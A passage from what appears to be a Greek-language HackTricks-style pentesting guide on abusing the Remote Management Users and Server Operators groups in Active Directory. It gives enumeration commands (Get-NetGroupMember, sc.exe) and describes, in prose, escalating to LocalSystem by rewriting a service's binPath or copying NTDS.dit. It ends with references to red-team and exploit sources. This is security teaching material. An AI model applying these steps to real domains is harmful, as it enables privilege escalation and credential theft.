#### <span class="translation-source-anchor" id="remote-management-users"></span>Χρήστες απομακρυσμένης διαχείρισης

Τα μέλη μπορούν να αποκτούν πρόσβαση σε υπολογιστές μέσω του **Windows Remote Management (WinRM)**. Η απαρίθμηση αυτών των μελών γίνεται ως εξής:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Για τεχνικές εκμετάλλευσης που σχετίζονται με το **WinRM**, θα πρέπει να συμβουλευτείτε την αντίστοιχη τεκμηρίωση.

#### <span class="translation-source-anchor" id="server-operators"></span>Χειριστές διακομιστών

Αυτή η ομάδα έχει δικαιώματα για την εκτέλεση διαφόρων ρυθμίσεων στους Ελεγκτές Τομέα, συμπεριλαμβανομένων των προνομίων δημιουργίας αντιγράφων ασφαλείας και επαναφοράς, αλλαγής της ώρας του συστήματος και τερματισμού λειτουργίας του συστήματος.<sup>[[1]](#references)</sup> Για την απαρίθμηση των μελών, παρέχεται η εξής εντολή:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Στους Ελεγκτές Τομέα, οι `Server Operators` συνήθως κληρονομούν αρκετά δικαιώματα ώστε να **αναδιαμορφώνουν ή να εκκινούν/διακόπτουν υπηρεσίες** και λαμβάνουν επίσης `SeBackupPrivilege`/`SeRestorePrivilege` μέσω της προεπιλεγμένης πολιτικής DC. Στην πράξη, αυτό τους καθιστά γέφυρα ανάμεσα στην **κατάχρηση ελέγχου υπηρεσιών** και την **εξαγωγή NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Η αδυναμία απαρίθμησης υπηρεσιών δεν αποκλείει την πρόσβαση σε μια **γνωστή υπηρεσία**. Το Service Control Manager ελέγχει ξεχωριστά το `SC_MANAGER_ENUMERATE_SERVICE` για την απαρίθμηση και το `SC_MANAGER_CONNECT`· το άνοιγμα μιας υπηρεσίας με όνομα ελέγχει τα δικά του δικαιώματα, συμπεριλαμβανομένων των `SERVICE_CHANGE_CONFIG` και `SERVICE_START`. Ελέγξτε το ενεργό token και το ACL της συγκεκριμένης υπηρεσίας ακόμη κι όταν αποτυγχάνει ένα γενικό `sc.exe query`. Τα δικαιώματα αλλαγής διαμόρφωσης από μόνα τους υποδεικνύουν μόνο μια πιθανότητα: η ταυτότητα της υπηρεσίας, τα δικαιώματα εκκίνησης/διακοπής και η ύπαρξη ενός αξιοποιήσιμου trigger εξακολουθούν να καθορίζουν αν είναι δυνατή μια μετάβαση σε υψηλότερα προνόμια. Δείτε την [αναφορά της Microsoft για τα δικαιώματα πρόσβασης υπηρεσιών](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Αν το ACL μιας υπηρεσίας παραχωρεί σε αυτήν την ομάδα δικαιώματα αλλαγής/εκκίνησης, ορίστε στην υπηρεσία μια αυθαίρετη εντολή, εκκινήστε την ως `LocalSystem` και, στη συνέχεια, επαναφέρετε το αρχικό `binPath`. Αν ο έλεγχος υπηρεσιών είναι περιορισμένος, χρησιμοποιήστε ως εναλλακτική τις παραπάνω τεχνικές του `Backup Operators` για να αντιγράψετε το `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [ired.team – Προνομιούχοι λογαριασμοί και δικαιώματα token](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Κατάχρηση του SeLoadDriverPrivilege για κλιμάκωση προνομίων](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Κατάχρηση δικαιωμάτων GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Κατάχρηση GPO, Μέρος 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Οδηγός για Red Teamers σχετικά με τα GPO και τις OU](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Συνάρτηση ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — Ανώνυμο LDAP → Password Spray → SeBackupPrivilege → Διαχειριστής τομέα](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Παράρτημα C: Προστατευμένοι λογαριασμοί και ομάδες στο Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Πώς να καταχραστείτε και να δημιουργήσετε backdoor στο AdminSDHolder για να αποκτήσετε επιμονή ως διαχειριστής τομέα](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Κατάχρηση του προνομίου DnsAdmins για κλιμάκωση στο Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Πληροφορίες για την κατάχρηση της ακμής GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Συνάρτηση NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Κανόνες εξουσιοδότησης για την αναίρεση διαγραφής](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
